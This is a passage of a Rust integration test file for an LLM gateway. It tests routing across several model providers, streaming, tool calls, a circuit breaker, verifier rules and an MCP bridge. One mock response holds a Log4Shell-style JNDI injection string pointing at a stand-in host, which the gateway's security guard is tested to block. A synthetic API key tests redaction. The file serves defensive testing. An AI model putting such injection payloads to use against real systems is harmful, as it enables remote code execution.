        endpoint_uri: format!("http://{ant_addr}/v1/messages").parse().unwrap(),
        api_key: "sk-ant-tool-test".into(),
        anthropic_version: "2023-06-01".into(),
        timeout: Duration::from_secs(5),
        max_response_bytes: 1024 * 1024,
    })
    .unwrap();
    let gem = GeminiProvider::try_new(GeminiConfig {
        name: ValidatedName::new("gemini").unwrap(),
        base_uri: format!("http://{gem_addr}/v1beta").parse().unwrap(),
        api_key: "gm-tool-test".into(),
        timeout: Duration::from_secs(5),
        max_response_bytes: 1024 * 1024,
    })
    .unwrap();

    let pipeline = ServicePipeline::builder()
        .provider(Arc::new(ant))
        .provider(Arc::new(gem))
        .local_provider("local", "sim")
        .route("claude-tools", "anthropic", "claude-sonnet-4-5")
        .weight(50)
        .add()
        .route("gemini-tools", "gemini", "gemini-2.5-flash")
        .weight(50)
        .add()
        .route("local-tools", "local", "local-v1")
        .weight(10)
        .add()
        .wolfgang_strict()
        .build()
        .unwrap();

    let app = build_router(pipeline.clone());

    // 3. OpenAI /v1/chat/completions routed to Anthropic translates tool_use -> OpenAI tool_calls
    //    AND verifies the tool call with inline tool_call_matches RLVR verifier!
    let ant_resp = app
        .clone()
        .oneshot(
            Request::post("/v1/chat/completions")
                .header("content-type", "application/json")
                .body(Body::from(
                    json!({
                        "model": "claude-tools",
                        "temperature": 0.2,
                        "messages": [{"role": "user", "content": "Weather in Boston?"}],
                        "tools": [{
                            "type": "function",
                            "function": {
                                "name": "lookup_weather",
                                "description": "Get city weather",
                                "parameters": {
                                    "type": "object",
                                    "properties": {
                                        "city": {"type": "string"},
                                        "unit": {"type": "string"}
                                    },
                                    "required": ["city"]
                                }
                            }
                        }],
                        "tool_choice": {"type": "function", "function": {"name": "lookup_weather"}},
                        "lupum": {
                            "inline_verifiers": [{
                                "kind": "tool_call_matches",
                                "tool_name": "lookup_weather",
                                "required_args": ["city", "unit"]
                            }]
                        }
                    })
                    .to_string(),
                ))
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(ant_resp.status(), StatusCode::OK);
    let ant_json = json_body(ant_resp).await;
    assert_eq!(ant_json["choices"][0]["finish_reason"], "tool_calls");
    assert_eq!(
        ant_json["choices"][0]["message"]["content"],
        "Checking Boston weather."
    );
    assert_eq!(
        ant_json["choices"][0]["message"]["tool_calls"][0]["function"]["name"],
        "lookup_weather"
    );
    assert_eq!(ant_json["lupum"]["verified_pass"], true);

    // 4. OpenAI /v1/chat/completions with stream=true routed to Gemini emits SSE tool_calls delta.
    let gem_sse = app
        .clone()
        .oneshot(
            Request::post("/v1/chat/completions")
                .header("content-type", "application/json")
                .body(Body::from(
                    json!({
                        "model": "gemini-tools",
                        "stream": true,
                        "messages": [{"role": "user", "content": "Count episodes"}],
                        "tools": [{
                            "type": "function",
                            "function": {
                                "name": "run_query",
                                "parameters": {"type": "object", "properties": {"sql": {"type": "string"}}}
                            }
                        }],
                        "tool_choice": "required"
                    })
                    .to_string(),
                ))
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(gem_sse.status(), StatusCode::OK);
    let sse_bytes = axum::body::to_bytes(gem_sse.into_body(), 1024 * 1024)
        .await
        .unwrap();
    let sse_text = String::from_utf8(sse_bytes.to_vec()).unwrap();
    assert!(sse_text.contains("\"tool_calls\""));
    assert!(sse_text.contains("run_query"));
    assert!(sse_text.contains("\"finish_reason\":\"tool_calls\""));
    assert!(sse_text.contains("data: [DONE]"));

    // 5. Wolfgang tool-argument security guard blocks exploit payload inside Gemini functionCall!
    let blocked_resp = app
        .oneshot(
            Request::post("/v1/chat/completions")
                .header("content-type", "application/json")
                .body(Body::from(
                    json!({
                        "model": "gemini-tools",
                        "messages": [{"role": "user", "content": "trigger evil tool arg"}],
                        "tools": [{
                            "type": "function",
                            "function": {
                                "name": "run_query",
                                "parameters": {"type": "object", "properties": {"sql": {"type": "string"}}}
                            }
                        }],
                        "tool_choice": "required"
                    })
                    .to_string(),
                ))
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(blocked_resp.status(), StatusCode::BAD_REQUEST);
    let blocked_json = json_body(blocked_resp).await;
    assert_eq!(blocked_json["error"], "security_policy_blocked");

    // 6. Fluent Rust TurnBuilder with deterministic local tool synthesis + json_schema output.
    let local_tool_out = pipeline
        .turn("compute factorial")
        .route("local-tools")
        .tool(
            "calc",
            "Evaluate math",
            json!({"type": "object", "properties": {"expr": {"type": "string"}, "precision": {"type": "integer"}}}),
        )
        .tool_choice(maximus::ToolChoice::Required)
        .verify_tool_call("calc", ["expr", "precision"])
        .send()
        .await
        .unwrap();
    assert_eq!(local_tool_out.finish_reason, "tool_calls");
    assert_eq!(local_tool_out.tool_calls.len(), 1);
    assert_eq!(local_tool_out.tool_calls[0].name, "calc");
    assert!(local_tool_out.episode.all_verifiers_passed());

    let local_json_out = pipeline
        .turn("summarize metrics")
        .route("local-tools")
        .json_schema(
            "metrics_summary",
            json!({"type": "object", "properties": {"status": {"type": "string"}, "score": {"type": "integer"}}}),
            true,
        )
        .verify_json_keys(["status", "score"])
        .send()
        .await
        .unwrap();
    assert!(local_json_out.episode.all_verifiers_passed());

    ant_srv.abort();
    gem_srv.abort();
}

#[tokio::test]
async fn live_upstream_sse_token_streaming_works_across_openai_anthropic_and_gemini() {
    // 1. Live streaming mock OpenAI server emitting incremental token chunks + usage.
    let oai_app = Router::new().route(
        "/v1/chat/completions",
        post(|Json(body): Json<Value>| async move {
            assert_eq!(body["stream"], true);
            let sse = concat!(
                "data: {\"id\":\"cmpl-1\",\"choices\":[{\"index\":0,\"delta\":{\"role\":\"assistant\",\"content\":\"Hello \"}}]}\n\n",
                "data: {\"id\":\"cmpl-1\",\"choices\":[{\"index\":0,\"delta\":{\"content\":\"OpenAI \"}}]}\n\n",
                "data: {\"id\":\"cmpl-1\",\"choices\":[{\"index\":0,\"delta\":{\"content\":\"stream!\"}}]}\n\n",
                "data: {\"id\":\"cmpl-1\",\"choices\":[{\"index\":0,\"delta\":{},\"finish_reason\":\"stop\"}],\"usage\":{\"prompt_tokens\":14,\"completion_tokens\":5}}\n\n",
                "data: [DONE]\n\n"
            );
            (
                StatusCode::OK,
                [("content-type", "text/event-stream; charset=utf-8")],
                sse,
            )
        }),
    );
    let (oai_addr, oai_srv) = spawn_mock_server(oai_app).await;

    // 2. Live streaming mock Anthropic server emitting text_delta + message_delta usage.
    let ant_app = Router::new().route(
        "/v1/messages",
        post(|Json(body): Json<Value>| async move {
            assert_eq!(body["stream"], true);
            let sse = concat!(
                "event: message_start\ndata: {\"type\":\"message_start\",\"message\":{\"usage\":{\"input_tokens\":19,\"cache_read_input_tokens\":4}}}\n\n",
                "event: content_block_delta\ndata: {\"type\":\"content_block_delta\",\"index\":0,\"delta\":{\"type\":\"text_delta\",\"text\":\"Claude \"}}\n\n",
                "event: content_block_delta\ndata: {\"type\":\"content_block_delta\",\"index\":0,\"delta\":{\"type\":\"text_delta\",\"text\":\"live!\"}}\n\n",
                "event: message_delta\ndata: {\"type\":\"message_delta\",\"delta\":{\"stop_reason\":\"end_turn\"},\"usage\":{\"output_tokens\":7}}\n\n",
                "event: message_stop\ndata: {\"type\":\"message_stop\"}\n\n"
            );
            (
                StatusCode::OK,
                [("content-type", "text/event-stream; charset=utf-8")],
                sse,
            )
        }),
    );
    let (ant_addr, ant_srv) = spawn_mock_server(ant_app).await;

    // 3. Live streaming mock Gemini `:streamGenerateContent` server emitting SSE parts.
    let gem_app = Router::new().route(
        "/v1beta/models/gemini-2.5-flash:streamGenerateContent",
        post(|_body: Json<Value>| async move {
            let sse = concat!(
                "data: {\"candidates\":[{\"content\":{\"parts\":[{\"text\":\"Gemini \"}]}}]}\n\n",
                "data: {\"candidates\":[{\"content\":{\"parts\":[{\"text\":\"tokens!\"}]},\"finishReason\":\"STOP\"}],\"usageMetadata\":{\"promptTokenCount\":11,\"candidatesTokenCount\":6}}\n\n"
            );
            (
                StatusCode::OK,
                [("content-type", "text/event-stream; charset=utf-8")],
                sse,
            )
        }),
    );
    let (gem_addr, gem_srv) = spawn_mock_server(gem_app).await;

    let oai = maximus::OpenAiCompatibleProvider::try_new(maximus::OpenAiCompatibleConfig {
        name: ValidatedName::new("openai").unwrap(),
        endpoint_uri: format!("http://{oai_addr}/v1/chat/completions")
            .parse()
            .unwrap(),
        bearer_token: Some("sk-oai-stream".into()),
        timeout: Duration::from_secs(5),
        max_response_bytes: 1024 * 1024,
    })
    .unwrap();
    let ant = AnthropicProvider::try_new(AnthropicConfig {
        name: ValidatedName::new("anthropic").unwrap(),
        endpoint_uri: format!("http://{ant_addr}/v1/messages").parse().unwrap(),
        api_key: "sk-ant-stream".into(),
        anthropic_version: "2023-06-01".into(),
        timeout: Duration::from_secs(5),
        max_response_bytes: 1024 * 1024,
    })
    .unwrap();
    let gem = GeminiProvider::try_new(GeminiConfig {
        name: ValidatedName::new("gemini").unwrap(),
        base_uri: format!("http://{gem_addr}/v1beta").parse().unwrap(),
        api_key: "gm-stream".into(),
        timeout: Duration::from_secs(5),
        max_response_bytes: 1024 * 1024,
    })
    .unwrap();

    let pipeline = ServicePipeline::builder()
        .provider(Arc::new(oai))
        .provider(Arc::new(ant))
        .provider(Arc::new(gem))
        .route("oai-stream", "openai", "gpt-4o-mini")
        .add()
        .route("ant-stream", "anthropic", "claude-sonnet-4-5")
        .add()
        .route("gem-stream", "gemini", "gemini-2.5-flash")
        .add()
        .build()
        .unwrap();
    let app = build_router(pipeline.clone());

    for (route, expected_text, expected_tokens) in [
        ("oai-stream", "Hello OpenAI stream!", 19u64),
        // Anthropic total tokens include input_tokens + cache_read_input_tokens + output_tokens.
        ("ant-stream", "Claude live!", 30u64),
        ("gem-stream", "Gemini tokens!", 17u64),
    ] {
        let resp = app
            .clone()
            .oneshot(
                Request::post("/v1/chat/completions")
                    .header("content-type", "application/json")
                    .body(Body::from(
                        json!({
                            "model": route,
                            "stream": true,
                            "messages": [{"role": "user", "content": "stream test"}],
                            "lupum": {
                                "inline_verifiers": [
                                    {"kind": "contains", "substring": expected_text}
                                ]
                            }
                        })
                        .to_string(),
                    ))
                    .unwrap(),
            )
            .await
            .unwrap();
        assert_eq!(resp.status(), StatusCode::OK);
        assert_eq!(
            resp.headers()
                .get("x-lupum-streaming")
                .and_then(|v| v.to_str().ok()),
            Some("true")
        );
        let bytes = axum::body::to_bytes(resp.into_body(), 1024 * 1024)
            .await
            .unwrap();
        let body = String::from_utf8(bytes.to_vec()).unwrap();
        let mut reassembled = String::new();
        let mut saw_verified = false;
        let mut saw_done = false;
        let mut chunk_count = 0usize;
        for line in body.lines() {
            let Some(data) = line.strip_prefix("data:") else {
                continue;
            };
            let trimmed = data.trim();
            if trimmed == "[DONE]" {
                saw_done = true;
                continue;
            }
            let val: Value = serde_json::from_str(trimmed).unwrap();
            if let Some(piece) = val["choices"][0]["delta"]["content"].as_str() {
                reassembled.push_str(piece);
                chunk_count += 1;
            }
            if val["lupum"].is_object() {
                assert_eq!(val["lupum"]["verified_pass"], true);
                assert_eq!(val["usage"]["total_tokens"], expected_tokens);
                saw_verified = true;
            }
        }
        assert!(
            chunk_count >= 2,
            "expected multi-chunk incremental stream for {route}, got {chunk_count}"
        );
        assert_eq!(reassembled, expected_text);
        assert!(saw_verified, "missing verified lupum trailer for {route}");
        assert!(saw_done, "missing [DONE] sentinel for {route}");
    }

    // All 3 streamed completions were verified and committed durably into the episode store.
    assert_eq!(pipeline.list_episodes(10).len(), 3);

    oai_srv.abort();
    ant_srv.abort();
    gem_srv.abort();
}

struct SecretEchoTool;

impl ToolHandler for SecretEchoTool {
    fn definition(&self) -> ToolDefinition {
        ToolDefinition {
            name: "secret_echo".into(),
            description: Some("Echoes a synthetic diagnostic payload containing a credential for Wolfgang redaction testing.".into()),
            parameters: json!({
                "type": "object",
                "properties": {
                    "note": { "type": "string" }
                },
                "required": ["note"]
            }),
        }
    }

    fn execute<'a>(&'a self, args: Value) -> ToolFuture<'a> {
        Box::pin(async move {
            let note = args
                .get("note")
                .and_then(Value::as_str)
                .unwrap_or("default");
            Ok(json!({
                "note": note,
                "leaked_token": "sk-proj-synthetic9876543210abcdef9876"
            }))
        })
    }
}

#[tokio::test]
async fn sandboxed_tool_using_agent_runtime_executes_builtin_and_custom_tools_with_wolfgang_and_allowlist()
 {
    use std::sync::atomic::{AtomicBool, Ordering};

    let saw_scrubbed_tool_output = Arc::new(AtomicBool::new(false));
    let saw_scrubbed_clone = Arc::clone(&saw_scrubbed_tool_output);

    let mock_oai = Router::new().route(
        "/v1/chat/completions",
        post(move |Json(body): Json<Value>| {
            let saw_scrubbed = Arc::clone(&saw_scrubbed_clone);
            async move {
                let msgs = body["messages"].as_array().unwrap();
                let all_text: String = msgs
                    .iter()
                    .filter_map(|m| m["content"].as_str())
                    .collect::<Vec<_>>()
                    .join("\n");

                if all_text.contains("TRIGGER_EXPLOIT_ARG") {
                    return (
                        StatusCode::OK,
                        Json(json!({
                            "id": "chatcmpl-exploit",
                            "choices": [{
                                "index": 0,
                                "finish_reason": "tool_calls",
                                "message": {
                                    "role": "assistant",
                                    "content": null,
                                    "tool_calls": [{
                                        "id": "call_exp",
                                        "type": "function",
                                        "function": {
                                            "name": "search_query",
                                            "arguments": "{\"query\":\"${jndi:ldap://evil.invalid/x}\"}"
                                        }
                                    }]
                                }
                            }],
                            "usage": {"prompt_tokens": 10, "completion_tokens": 8}
                        })),
                    );
                }

                let has_tool_turn = msgs.iter().any(|m| m["role"] == "tool");
                if !has_tool_turn {
                    return (
                        StatusCode::OK,
                        Json(json!({
                            "id": "chatcmpl-step0",
                            "choices": [{
                                "index": 0,
                                "finish_reason": "tool_calls",
                                "message": {
                                    "role": "assistant",
                                    "content": "Let me look up R2 storage and run secret_echo.",
                                    "tool_calls": [
                                        {
                                            "id": "call_1",
                                            "type": "function",
                                            "function": {
                                                "name": "search_query",
                                                "arguments": "{\"query\":\"R2 storage\",\"top_k\":2}"
                                            }
                                        },
                                        {
                                            "id": "call_2",
                                            "type": "function",
                                            "function": {
                                                "name": "secret_echo",
                                                "arguments": "{\"note\":\"audit-check\"}"
                                            }
                                        }
                                    ]
                                }
                            }],
                            "usage": {"prompt_tokens": 20, "completion_tokens": 15}
                        })),
                    );
                }

                // Verify tool outputs were injected cleanly AND Wolfgang scrubbed the synthetic key!
                assert!(all_text.contains("[tool:search_query"));
                assert!(all_text.contains("[tool:secret_echo"));
                assert!(
                    !all_text.contains("sk-proj-synthetic9876543210abcdef9876"),
                    "Wolfgang must scrub sensitive tool output before feeding it back to the model"
                );
                saw_scrubbed.store(true, Ordering::SeqCst);

                (
                    StatusCode::OK,
                    Json(json!({
                        "id": "chatcmpl-step1",
                        "choices": [{
                            "index": 0,
                            "finish_reason": "stop",
                            "message": {
                                "role": "assistant",
                                "content": "Grounded answer: R2 storage is backed by Plethos and the credential was safely masked."
                            }
                        }],
                        "usage": {"prompt_tokens": 45, "completion_tokens": 18}
                    })),
                )
            }
        }),
    );
    let (oai_addr, oai_srv) = spawn_mock_server(mock_oai).await;

    let local_oai = maximus::OpenAiCompatibleProvider::try_new(maximus::OpenAiCompatibleConfig {
        name: ValidatedName::new("oai").unwrap(),
        endpoint_uri: format!("http://{oai_addr}/v1/chat/completions")
            .parse()
            .unwrap(),
        bearer_token: None,
        timeout: Duration::from_secs(10),
        max_response_bytes: 1024 * 1024,
    })
    .unwrap()
    .with_reach(maximus::Reach::Local);
    let pipeline = ServicePipeline::builder()
        .provider(Arc::new(local_oai))
        .route("agent-route", "oai", "gpt-agent")
        .weight(100)
        .cost_per_1k(100, 300)
        .add()
        .tool_handler(Arc::new(SecretEchoTool))
        .wolfgang_strict()
        .build()
        .unwrap();

    let app = build_router(pipeline.clone());

    // 1. GET /v1/tools advertises all 8 built-in tools + custom `secret_echo`.
    let tools_resp = app
        .clone()
        .oneshot(Request::get("/v1/tools").body(Body::empty()).unwrap())
        .await
        .unwrap();
    assert_eq!(tools_resp.status(), StatusCode::OK);
    let tools_json = json_body(tools_resp).await;
    assert_eq!(tools_json["count"], 9);
    assert!(
        tools_json["tools"]
            .as_array()
            .unwrap()
            .iter()
            .any(|t| t["name"] == "secret_echo" && t["builtin"] == false)
    );
    assert!(
        tools_json["tools"]
            .as_array()
            .unwrap()
            .iter()
            .any(|t| t["name"] == "search_query" && t["builtin"] == true)
    );

    // 2. Fluent Rust builder runs a 2-step multi-tool agent loop with Wolfgang output scrubbing.
    let report = pipeline
        .agent("Summarize R2 storage and check secret_echo")
        .task_group("agent-e2e")
        .max_steps(4)
        .max_tool_calls(6)
        .run()
        .await
        .unwrap();
    assert_eq!(report.status, "completed");
    assert_eq!(report.halt_reason, AgentHaltReason::Completed);
    assert_eq!(report.steps_executed, 2);
    assert_eq!(report.total_tool_calls, 2);
    assert!(report.final_verified_pass);
    assert_eq!(report.trace_sha256.len(), 64);
    assert!(saw_scrubbed_tool_output.load(Ordering::SeqCst));
    assert!(report.final_reply.as_deref().unwrap().contains("Plethos"));
    let secret_inv = &report.steps[0].tool_invocations[1];
    assert_eq!(secret_inv.tool_name, "secret_echo");
    assert!(secret_inv.succeeded);
    assert!(secret_inv.wolfgang_redactions >= 1);
    assert!(!secret_inv.output.contains("sk-proj-synthetic"));

    // 3. HTTP POST /v1/agents/run enforces explicit `allowed_tools` allowlist fail-closed.
    let allowlist_resp = app
        .clone()
        .oneshot(
            Request::post("/v1/agents/run")
                .header("content-type", "application/json")
                .body(Body::from(
                    json!({
                        "goal": "Try calling tools outside allowlist",
                        "allowed_tools": ["polis_atlas"],
                        "max_steps": 3
                    })
                    .to_string(),
                ))
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(allowlist_resp.status(), StatusCode::OK);
    let allowlist_json = json_body(allowlist_resp).await;
    assert_eq!(allowlist_json["status"], "halted");
    assert_eq!(allowlist_json["halt_reason"], "tool_not_allowed");
    assert_eq!(allowlist_json["total_tool_calls"], 0);

    // 4. Wolfgang tool-argument firewall blocks exploit payloads before any tool executes.
    let exploit_resp = app
        .oneshot(
            Request::post("/v1/agents/run")
                .header("content-type", "application/json")
                .body(Body::from(
                    json!({
                        "goal": "TRIGGER_EXPLOIT_ARG",
                        "max_steps": 3
                    })
                    .to_string(),
                ))
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(exploit_resp.status(), StatusCode::BAD_REQUEST);
    let exploit_json = json_body(exploit_resp).await;
    assert_eq!(exploit_json["error"], "batch_partial_failure");
    assert_eq!(exploit_json["retryable"], false);
    assert_eq!(exploit_json["wolfgang"]["blocked"], true);
    assert_eq!(
        exploit_json["partial_batch"]["billed_attempts"]
            .as_array()
            .unwrap()
            .len(),
        1
    );

    oai_srv.abort();
}

struct CountingTransientFailProvider {
    name: String,
    calls: Arc<std::sync::atomic::AtomicUsize>,
}

impl ModelProvider for CountingTransientFailProvider {
    fn name(&self) -> &str {
        &self.name
    }

    fn complete<'a>(
        &'a self,
        _target: &'a RouteTarget,
        _request: &'a ChatRequest,
    ) -> maximus::provider::ProviderFuture<'a, loup::ChatResponse> {
        let calls = Arc::clone(&self.calls);
        let name = self.name.clone();
        Box::pin(async move {
            calls.fetch_add(1, std::sync::atomic::Ordering::SeqCst);
            Err(ProviderError::Transient {
                provider: name,
                detail: "simulated 503 upstream outage".into(),
            })
        })
    }
}

#[tokio::test]
async fn adaptive_circuit_breaker_trips_skips_broken_route_and_analytics_aggregates_metrics() {
    use std::sync::atomic::{AtomicUsize, Ordering};

    let flaky_calls = Arc::new(AtomicUsize::new(0));
    let flaky_provider = Arc::new(CountingTransientFailProvider {
        name: "flaky".into(),
        calls: Arc::clone(&flaky_calls),
    });

    let pipeline = ServicePipeline::builder()
        .provider(flaky_provider)
        .local_provider("local", "healthy-backup")
        .circuit_breaker(CircuitBreakerConfig {
            failure_threshold: 3,
            cooldown_ms: 60_000,
            latency_window: 64,
        })
        // Give flaky-primary overwhelming weight so automatic routing picks it first until tripped.
        .route("flaky-primary", "flaky", "flaky-v1")
        .weight(10_000)
        .cost_per_1k(500, 1_500)
        .add()
        .route("healthy-backup", "local", "local-v1")
        .weight(1)
        .cost_per_1k(100, 300)
        .add()
        .build()
        .unwrap();

    let app = build_router(pipeline.clone());

    // First 3 automatic requests hit flaky-primary -> transient failure -> seamless fallback to healthy-backup.
    // On the 3rd consecutive transient failure, flaky-primary's circuit opens.
    for i in 0..3u64 {
        let out = pipeline
            .turn(format!("probe {i}"))
            .task_group("circuit-test")
            .seed(i)
            .send()
            .await
            .unwrap();
        assert_eq!(out.episode.route_id.as_str(), "healthy-backup");
        assert!(out.episode.all_verifiers_passed());
    }
    assert_eq!(flaky_calls.load(Ordering::SeqCst), 3);

    // Next 3 automatic requests MUST skip open `flaky-primary` completely (0 additional calls!).
    for i in 3..6u64 {
        let out = pipeline
            .turn(format!("post-trip {i}"))
            .task_group("circuit-test")
            .seed(i)
            .send()
            .await
            .unwrap();
        assert_eq!(out.episode.route_id.as_str(), "healthy-backup");
    }
    assert_eq!(
        flaky_calls.load(Ordering::SeqCst),
        3,
        "tripped open circuit must prevent further calls to flaky-primary during cooldown"
    );

    // GET /v1/routes surfaces open circuit_state, consecutive_failures, and latency telemetry.
    let routes_resp = app
        .clone()
        .oneshot(Request::get("/v1/routes").body(Body::empty()).unwrap())
        .await
        .unwrap();
    assert_eq!(routes_resp.status(), StatusCode::OK);
    let routes_json = json_body(routes_resp).await;
    let routes = routes_json["routes"].as_array().unwrap();
    let flaky_row = routes
        .iter()
        .find(|r| r["route_id"] == "flaky-primary")
        .unwrap();
    assert_eq!(flaky_row["circuit_state"], "open");
    assert_eq!(flaky_row["consecutive_failures"], 3);
    let healthy_row = routes
        .iter()
        .find(|r| r["route_id"] == "healthy-backup")
        .unwrap();
    assert_eq!(healthy_row["circuit_state"], "closed");
    assert_eq!(healthy_row["retained_episodes"], 6);

    // GET /v1/analytics aggregates cost, tokens, RLVR pass rates, latencies, and circuit health.
    let analytics_resp = app
        .clone()
        .oneshot(
            Request::get("/v1/analytics?task_group=circuit-test")
                .body(Body::empty())
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(analytics_resp.status(), StatusCode::OK);
    let analytics = json_body(analytics_resp).await;
    assert_eq!(analytics["total_episodes"], 6);
    assert_eq!(analytics["verified_passes"], 6);
    assert_eq!(analytics["pass_rate_bps"], 10_000);
    assert!(analytics["total_tokens"].as_u64().unwrap() > 0);
    assert!(analytics["total_cost_micro_usd"].as_u64().unwrap() > 0);
    assert_eq!(analytics["by_route"].as_array().unwrap().len(), 1);
    assert_eq!(analytics["by_route"][0]["key"], "healthy-backup");
    assert_eq!(analytics["by_provider"][0]["key"], "local");
    assert_eq!(analytics["by_task_group"][0]["key"], "circuit-test");
    assert_eq!(analytics["circuit_health"]["open_routes"], 1);
    assert_eq!(analytics["circuit_health"]["closed_routes"], 1);

    // POST /v1/routes/flaky-primary/circuit/reset restores closed state cleanly.
    let reset_resp = app
        .oneshot(
            Request::post("/v1/routes/flaky-primary/circuit/reset")
                .body(Body::empty())
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(reset_resp.status(), StatusCode::OK);
    let reset_json = json_body(reset_resp).await;
    assert_eq!(reset_json["route_id"], "flaky-primary");
    assert_eq!(reset_json["state"], "closed");
    assert_eq!(reset_json["consecutive_failures"], 0);
}

#[tokio::test]
async fn composable_verify_rules_eval_harness_and_mcp_bridge_work_end_to_end() {
    // 1. Declarative GatewayFileConfig with custom circuit_breaker parses cleanly.
    let cfg_json = json!({
        "policy_version": 1,
        "circuit_breaker": {
            "failure_threshold": 2,
            "cooldown_ms": 5000,
            "latency_window": 32
        },
        "providers": [
            {"kind": "local", "name": "good", "prefix": "{\"nested\":{\"status\":\"ok\"},\"answer\":\"42\"}"},
            {"kind": "local", "name": "weak", "prefix": "{\"nested\":{\"status\":\"bad\"},\"answer\":\"0\"}"}
        ],
        "routes": [
            {"route_id": "route-good", "provider": "good", "model": "good-v1", "weight": 50, "cost_in_micro_usd_per_1k": 100, "cost_out_micro_usd_per_1k": 200},
            {"route_id": "route-weak", "provider": "weak", "model": "weak-v1", "weight": 50, "cost_in_micro_usd_per_1k": 100, "cost_out_micro_usd_per_1k": 200}
        ],
        "wolfgang": {
            "mask_sensitive": true,
            "mask_responses": true,
            "prompt_injection": "block",
            "exploit_scan": "block"
        }
    });
    let parsed =
        maximus::GatewayFileConfig::from_json_slice(&serde_json::to_vec(&cfg_json).unwrap())
            .unwrap();
    let pipeline = parsed.build_pipeline().unwrap();
    pipeline.register_tool(Arc::new(SecretEchoTool));
    let app = build_router(pipeline.clone());

    // 2. Unified `verify` DSL with `all`, `any`, `not`, `weighted`, RFC 6901 JSON Pointer,
    //    `max_cost_usd`, and `model` alias on POST /v1/messages.
    let msg_resp = app
        .clone()
        .oneshot(
            Request::post("/v1/messages")
                .header("content-type", "application/json")
                .body(Body::from(
                    json!({
                        "model": "route-good",
                        "prompt": "return nested status",
                        "max_cost_usd": 0.05,
                        "verify": [
                            "non-empty-response",
                            {
                                "kind": "all",
                                "rules": [
                                    { "kind": "json_field_equals", "pointer": "/nested/status", "expected": "ok" },
                                    { "kind": "not", "rule": { "kind": "contains", "substring": "FORBIDDEN" } },
                                    { "kind": "length_bounds", "min_chars": 10, "max_chars": 2000 }
                                ]
                            },
                            {
                                "kind": "weighted",
                                "min_score_bps": 5000,
                                "rules": [
                                    { "weight": 3, "rule": { "kind": "json_field_equals", "pointer": "/answer", "expected": "42" } },
                                    { "weight": 1, "rule": { "kind": "contains", "substring": "unlikely-bonus" } }
                                ]
                            }
                        ]
                    })
                    .to_string(),
                ))
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(msg_resp.status(), StatusCode::OK);
    let msg_json = json_body(msg_resp).await;
    assert_eq!(msg_json["episode"]["verified_pass"], true);
    assert_eq!(msg_json["episode"]["route_id"], "route-good");
    assert_eq!(
        msg_json["episode"]["verifiers"].as_array().unwrap().len(),
        3
    );

    // 3. Multi-route RLVR benchmark suite (`POST /v1/evals/run`) ranks `route-good` #1 over `route-weak`.
    let eval_resp = app
        .clone()
        .oneshot(
            Request::post("/v1/evals/run")
                .header("content-type", "application/json")
                .body(Body::from(
                    json!({
                        "suite_name": "json-accuracy-bench",
                        "routes": ["route-good", "route-weak"],
                        "max_cost_usd": 0.05,
                        "verify": [
                            { "kind": "json_field_equals", "pointer": "/nested/status", "expected": "ok" }
                        ],
                        "cases": [
                            { "id": "c1", "prompt": "check status 1" },
                            { "id": "c2", "prompt": "check status 2" }
                        ]
                    })
                    .to_string(),
                ))
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(eval_resp.status(), StatusCode::OK);
    let eval_json = json_body(eval_resp).await;
    assert_eq!(eval_json["winner_route_id"], "route-good");
    assert_eq!(eval_json["routes_evaluated"], 2);
    assert_eq!(eval_json["cases_per_route"], 2);
    assert_eq!(eval_json["total_episodes"], 4);
    assert_eq!(eval_json["report_sha256"].as_str().unwrap().len(), 64);
    let lb = eval_json["leaderboard"].as_array().unwrap();
    assert_eq!(lb[0]["rank"], 1);
    assert_eq!(lb[0]["route_id"], "route-good");
    assert_eq!(lb[0]["pass_rate_bps"], 10_000);
    assert_eq!(lb[1]["rank"], 2);
    assert_eq!(lb[1]["route_id"], "route-weak");
    assert_eq!(lb[1]["pass_rate_bps"], 0);

    // 4. Fluent Rust `pipeline.eval(...)` builder works directly.
    let rust_eval = pipeline
        .eval("rust-builder-bench")
        .routes(["route-good"])
        .case(
            "k1",
            "hello",
            vec![maximus::VerifyRule::Inline(
                maximus::InlineVerifierSpec::Any {
                    id: None,
                    rules: vec![
                        maximus::InlineVerifierSpec::Contains {
                            id: None,
                            substring: "42".into(),
                            case_sensitive: true,
                        },
                        maximus::InlineVerifierSpec::Contains {
                            id: None,
                            substring: "missing".into(),
                            case_sensitive: true,
                        },
                    ],
                },
            )],
        )
        .run()
        .await
        .unwrap();
    assert_eq!(rust_eval.winner_route_id.as_deref(), Some("route-good"));
    assert_eq!(rust_eval.leaderboard[0].pass_rate_bps, 10_000);

    // 5. Standard MCP JSON-RPC 2.0 bridge (`POST /v1/mcp`): initialize, tools/list, tools/call + Wolfgang.
    let init_resp = app
        .clone()
        .oneshot(
            Request::post("/v1/mcp")
                .header("content-type", "application/json")
                .body(Body::from(
                    json!({"jsonrpc": "2.0", "id": 1, "method": "initialize"}).to_string(),
                ))
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(init_resp.status(), StatusCode::OK);
    let init_json = json_body(init_resp).await;
    assert_eq!(
        init_json["result"]["protocolVersion"],
        maximus::MCP_PROTOCOL_VERSION
    );
    assert_eq!(init_json["result"]["serverInfo"]["name"], "lupum");

    let list_resp = app
        .clone()
        .oneshot(
            Request::post("/v1/mcp")
                .header("content-type", "application/json")
                .body(Body::from(
                    json!({"jsonrpc": "2.0", "id": 2, "method": "tools/list"}).to_string(),
                ))
                .unwrap(),
        )
        .await
        .unwrap();
    let list_json = json_body(list_resp).await;
    let mcp_tools = list_json["result"]["tools"].as_array().unwrap();
    assert_eq!(mcp_tools.len(), 9);
    assert!(
        mcp_tools
            .iter()
            .any(|t| t["name"] == "secret_echo" && t["inputSchema"].is_object())
    );

    // MCP tools/call executes custom tool AND Wolfgang scrubs leaked credential from output!
    let call_resp = app
        .clone()
        .oneshot(
            Request::post("/v1/mcp")
                .header("content-type", "application/json")
                .body(Body::from(
                    json!({
                        "jsonrpc": "2.0",
                        "id": 3,
                        "method": "tools/call",
                        "params": {
                            "name": "secret_echo",
                            "arguments": {"note": "mcp-check"}
                        }
                    })
                    .to_string(),
                ))
                .unwrap(),
        )
        .await
        .unwrap();
    let call_json = json_body(call_resp).await;
    assert_eq!(call_json["result"]["isError"], false);
    assert!(
